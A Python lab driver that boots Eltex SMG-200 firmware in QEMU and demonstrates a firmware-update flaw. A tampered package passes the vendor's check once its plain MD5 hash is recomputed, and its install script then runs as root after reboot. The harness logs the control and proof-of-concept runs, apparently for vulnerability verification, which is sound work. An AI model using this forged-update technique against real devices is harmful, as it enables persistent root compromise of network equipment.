#!/usr/bin/env python3
"""B09-28 lab driver (host side).

Boots the unmodified Eltex SMG-200 firmware (vendor kernel + vendor rootfs + vendor init) in
qemu-system-aarch64, then types the PoC through a root operator shell on the guest's second serial
line (virtio console hvc0). The firmware files are fetched with the vendor's own downloader
(`/usr/local/scripts/get_firmware tftp ...`) from QEMU's built-in TFTP server, so the vendor path
download -> /tmp/firmware/firmware.tar.gz -> test_firmware runs unmodified.

usage: vm_poc.py <work_dir> <out_dir> [--skip-control] [--skip-reboot]

needs the build_lab.py output (<work>/emmc.raw, observed.gz, tftp/, poc/manifest.json)
writes <out>/qemu-command.txt, console.log (vendor serial), hvc0.raw, transcript.txt, run.json
"""
import datetime, json, re, shlex, signal, socket, subprocess, sys, threading, time
from pathlib import Path

W = Path(sys.argv[1]).resolve()
O = Path(sys.argv[2]).resolve()
SKIP_CONTROL = "--skip-control" in sys.argv
SKIP_REBOOT = "--skip-reboot" in sys.argv
O.mkdir(parents=True, exist_ok=True)
manifest = json.loads((W / "poc/manifest.json").read_text())
GUEST_IP, LAB_IP = "192.168.1.2", "192.168.1.1"
CTL = "smg200_firmware_tampered_stale_hash.bin"
POC = "smg200_firmware_tampered.bin"
TAG = "B09-28-poc"
PAYLOAD_LINE = "B09-28-PoC: attacker code executed as [uid=0(root) gid=0(root)]"
ANSI = re.compile(rb"\x1b\[[0-9;?]*[A-Za-z]")


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec="seconds")


def clean(b):
    b = ANSI.sub(b"", b.replace(b"\r", b"\n"))
    return re.sub(b"\n+", b"\n", b).strip(b"\n").decode("utf-8", "replace")


class Chan:
    """Operator channel: one non-interactive root shell behind a unix socket."""

    def __init__(self, path, raw):
        self.path, self.raw = str(path), raw
        self.lock = threading.Lock()
        self.buf = bytearray()
        self.s = None
        self.n = 0

    def connect(self, tries=150):
        for _ in range(tries):
            try:
                s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                s.connect(self.path)
                break
            except OSError:
                s.close()
                time.sleep(0.2)
        else:
            raise SystemExit("cannot connect to " + self.path)
        self.s = s
        with self.lock:
            self.buf = bytearray()
        threading.Thread(target=self._read, daemon=True).start()

    def _read(self):
        while True:
            try:
                d = self.s.recv(65536)
            except OSError:
                d = b""
            if not d:
                self.s = None
                return
            with self.lock:
                self.buf += d
            self.raw.write(d)
            self.raw.flush()

    def run(self, cmd, timeout=60):
        if self.s is None:
            self.connect()
        self.n += 1
        tag = "__TAG_%d__" % self.n
        time.sleep(0.3)
        with self.lock:
            start = len(self.buf)
        self.s.sendall((cmd + ' 2>&1; echo "%s$?"\n' % tag).encode())
        end = time.time() + timeout
        pat = re.compile(re.escape(tag.encode()) + rb"(\d+)\s")
        while time.time() < end:
            if self.s is None:
                return None, "(channel closed)"
            with self.lock:
                data = bytes(self.buf[start:])
            m = pat.search(data)
            if m:
                out = data[:m.start()]
                k = out.find(b'$?"')          # drop the tty echo of the typed line, if the tty echoes
                if 0 <= k < 600:
                    nl = out.find(b"\n", k)
                    if nl >= 0:
                        out = out[nl + 1:]
                return int(m.group(1)), clean(out)
            time.sleep(0.25)
        with self.lock:
            data = bytes(self.buf[start:])
        k = data.find(b'$?"')                      # same echo stripping as above
        if 0 <= k < 600:
            nl = data.find(b"\n", k)
            if nl >= 0:
                data = data[nl + 1:]
        return None, clean(data) + "\n(timeout after %ds)" % timeout


T = open(O / "transcript.txt", "w", encoding="utf-8", newline="\n")


def say(s=""):
    print(s, flush=True)
    T.write(s + "\n")
    T.flush()


def step(c, cmd, timeout=60):
    t0 = time.time()
    say("\n[%s] $ %s" % (now(), cmd))
    sys.stdout.flush()
    rc, out = c.run(cmd, timeout)
    say(out)
    say("[exit code: %s, %.1fs]" % (rc, time.time() - t0))
    return rc, out


def wait_boot(c, first, t_max=300):
    """Wait until the vendor init has finished: rc.params installed the application set and the
    vendor network start-up has configured eth0 (192.168.1.2) with its default route."""
    t0 = time.time()
    if first:
        time.sleep(8)
        try:
            c.connect(tries=1)
        except SystemExit:
            c.connect()
    probe = ("test -x /usr/bin/smg/webspp && ifconfig eth0 | grep -q 'inet addr:192.168.1.2'"
             " && route -n | grep -q '192.168.1.1' && echo BOOTREADY")
    tries = 0
    while time.time() - t0 < t_max:
        tries += 1
        rc, out = c.run(probe, 25)
        if rc is not None and tries in (1, 2, 3, 4, 5, 6, 8, 10, 14, 20):
            say("\n[%s] still booting (uptime %s s, route: %s)" % (
                now(), c.run("cut -d. -f1 /proc/uptime", 20)[1].strip(),
                " ".join(c.run("route -n | tail -n +3", 20)[1].split())))
        if rc == 0 and "BOOTREADY" in out:
            say("\n[%s] guest is up after %.0fs (vendor rc.params installed /usr/bin/smg/webspp, eth0 has"
                " 192.168.1.2 and the default route)" % (now(), time.time() - t0))
            return True
        if rc is None:
            say("\n[!] operator channel not answering: %s" % out.strip().splitlines()[-1:])
            if c.s is None:
                c.connect()
    say("\n[!] guest did not come up within %ds" % t_max)
    return False


sock = O / "hvc0.sock"
if sock.exists():
    sock.unlink()
cmd = ["qemu-system-aarch64", "-name", TAG, "-machine", "virt,highmem=off,gic-version=2", "-cpu", "cortex-a72",
       "-accel", "tcg", "-smp", "2", "-m", "1024M", "-nodefaults", "-display", "none", "-monitor", "none",
       "-serial", "file:" + str(O / "console.log"),
       "-chardev", "socket,id=obs,path=%s,server=on,wait=off" % sock,
       "-device", "virtio-serial-device", "-device", "virtconsole,chardev=obs",
       "-kernel", str(W / "pk/image/smg200_kernel"), "-initrd", str(W / "observed.gz"),
       "-append", "console=ttyAMA0,115200 earlycon=pl011,0x09000000 loglevel=7 root=/dev/ram0 rw "
                  "rootfstype=ext2 panic=1 init=/lab-init",
       "-drive", "file=%s,format=raw,if=none,id=emmc,snapshot=on" % (W / "emmc.raw"),
       "-device", "virtio-blk-device,drive=emmc",
       "-netdev", "user,id=lab,restrict=on,ipv6=off,net=192.168.1.0/24,host=%s,tftp=%s"
                  % (LAB_IP, W / "tftp"),
       "-device", "virtio-net-pci,addr=0x3,netdev=lab,mac=52:54:00:09:28:01"]
(O / "qemu-command.txt").write_text(shlex.join(cmd) + "\n")
say("B09-28 Eltex SMG-200 3.20.5.4900 -- full-system PoC run, started %s" % now())
say("qemu-system-aarch64 --version: " + subprocess.run(["qemu-system-aarch64", "--version"],
    stdout=subprocess.PIPE, text=True).stdout.splitlines()[0])
say("QEMU command line (full path in qemu-command.txt):")
_argv = shlex.split(shlex.join(cmd))[1:]
_pairs = []
while _argv:                                   # group "-option value" so the listing stays readable
    a = _argv.pop(0)
    _pairs.append(a if a.startswith("-") and not _argv or not a.startswith("-")
                  else a + ("" if _argv[0].startswith("-") else " " + _argv.pop(0)))
say("  qemu-system-aarch64 " + " \\\n      ".join(_pairs))
report = {"start": now(), "pid": None, "verdicts": {}}


def abort(sig, frame):
    raise SystemExit(128 + sig)


for sig in (signal.SIGHUP, signal.SIGTERM, signal.SIGINT):
    signal.signal(sig, abort)
raw = open(O / "hvc0.raw", "wb")
c = Chan(sock, raw)
t_start = time.time()
p = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=open(O / "qemu.log", "wb"), stderr=subprocess.STDOUT)
report["pid"] = p.pid
V = report["verdicts"]
try:
    up = wait_boot(c, first=True)
    report["boot_seconds"] = round(time.time() - t_start, 1)
    if up:
        say("\n===== baseline: booted vendor firmware, before any update =====")
        step(c, "id; cat /proc/version")
        step(c, "cat /usr/local/version; cat /etc/devnames | grep DEVNAME=")
        step(c, "md5sum /usr/local/scripts/test_firmware /usr/local/scripts/get_firmware /tmp/fs/install")
        step(c, "df | grep -E '/boot|/tmp/fs|/tmp/disk'; ls -la /boot/image 2>&1 | head -3")
        if not SKIP_CONTROL:
            say("\n===== control: modified package, image.hash NOT recomputed (still the vendor value) =====")
            rc_ctl, out_ctl = step(c, "/usr/local/scripts/get_firmware tftp %s %s" % (CTL, LAB_IP), 900)
            _, after_ctl = step(c, "md5sum /tmp/fs/install; ls -d /boot/image 2>&1; ls /tmp/firmware 2>&1")
            V["control_rejected"] = (rc_ctl == 3 and "Bad Hash" in out_ctl
                                     and manifest["vendor_install_md5"] in after_ctl
                                     and "No such file" in after_ctl)
        say("\n===== PoC: same modified package, image.hash recomputed by the attacker (plain MD5) =====")
        rc_poc, out_poc = step(c, "/usr/local/scripts/get_firmware tftp %s %s" % (POC, LAB_IP), 900)
        V["poc_accepted_hash_correct"] = bool(rc_poc == 0 and "Hash correct" in out_poc)
        V["poc_firmware_installed"] = "Firmware installed" in (out_poc or "")
        _, boot_info = step(c, "ls -la /boot/image; cat /boot/image/buildinfo")
        V["forged_buildinfo_in_boot_partition"] = "POC=B09-28-tampered-package" in boot_info
        _, boot_md5 = step(c, "md5sum /boot/image/*")
        say("host-side md5 of the files inside the forged package (poc/manifest.json):")
        say(json.dumps(manifest["tampered_image_files_md5"], indent=2))
        _, fs_info = step(c, "md5sum /tmp/fs/install; grep -n 'B09-28' /tmp/fs/install; head -7 /tmp/fs/install")
        say("host-side md5: vendor fs/install = %s, forged fs/install = %s"
            % (manifest["vendor_install_md5"], manifest["tampered_install_md5"]))
        V["forged_install_staged_in_tmp_fs"] = manifest["tampered_install_md5"] in fs_info
        step(c, "test -e /etc/lab_poc_marker && cat /etc/lab_poc_marker"
             " || echo '(marker absent before reboot: rc.params only runs /tmp/fs/install at boot)'")
        if not SKIP_REBOOT:
            say("\n===== reboot: vendor /etc/init.d/rc.params now runs the attacker's /tmp/fs/install as root =====")
            _, u0 = step(c, "cut -d. -f1 /proc/uptime")
            say("\n[%s] $ reboot -f   (typed on the operator console; QEMU runs without -no-reboot, the guest restarts)"
                % now())
            sys.stdout.flush()
            time.sleep(0.3)
            c.s.sendall(b"reboot -f\n")
            t_rb = time.time()
            time.sleep(5)
            rebooted = False
            while time.time() - t_rb < 300:
                if c.s is None:
                    c.connect(tries=300)
                rc_u, up = c.run("cut -d. -f1 /proc/uptime", 20)
                try:
                    rebooted = rc_u is not None and int(up.strip().splitlines()[-1]) < int(u0.split()[-1]) - 5
                except (ValueError, IndexError, AttributeError):
                    rebooted = False
                if rebooted:
                    break
            say("[%s] guest came back after the reboot: %s (%.0fs); uptime now %s s, before the reboot %s s"
                % (now(), rebooted, time.time() - t_rb, up.strip().splitlines()[-1:], u0.strip()))
            up2 = wait_boot(c, first=False) if rebooted else False
            report["second_boot"] = up2
            if up2:
                _, m1 = step(c, "cat /etc/lab_poc_marker")
                _, m2 = step(c, "ls -la /tmp/disk/lab/; cat /tmp/disk/lab/proof_after_reboot.txt")
                step(c, "id; cat /boot/image/buildinfo | tail -1; md5sum /tmp/fs/install")
                V["payload_ran_as_root_after_reboot"] = (PAYLOAD_LINE in m1) and (PAYLOAD_LINE in m2)
        step(c, "poweroff -f", 10)
finally:
    time.sleep(3)
    if p.poll() is None:
        p.terminate()
        try:
            p.wait(timeout=15)
        except subprocess.TimeoutExpired:
            p.kill()
            p.wait()
    report["end"] = now()
    report["qemu_exit"] = p.returncode
    report["wall_seconds"] = round(time.time() - t_start, 1)
    try:
        con = (O / "console.log").read_bytes().replace(b"\r", b"").decode("utf-8", "replace")
        boots = con.count("[lab-init] boot") + con.count("[lab] exec")
        lines = con.splitlines()
        idx = [i for i, l in enumerate(lines) if "B09-28-PoC" in l]
        report["console_log"] = {"payload_lines": len(idx), "boots_with_lab_init": boots}
        V["payload_line_on_vendor_serial_console"] = bool(idx)
    except OSError:
        pass
    (O / "run.json").write_text(json.dumps(report, indent=2) + "\n")
    T.close()
    raw.close()
    print("DONE " + json.dumps(report["verdicts"]), flush=True)
left = subprocess.run("pgrep -a qemu-system | grep -F '%s' | grep -v grep || true" % TAG, shell=True,
                      stdout=subprocess.PIPE, text=True).stdout
print("leftover qemu processes for this run: %r" % left, flush=True)
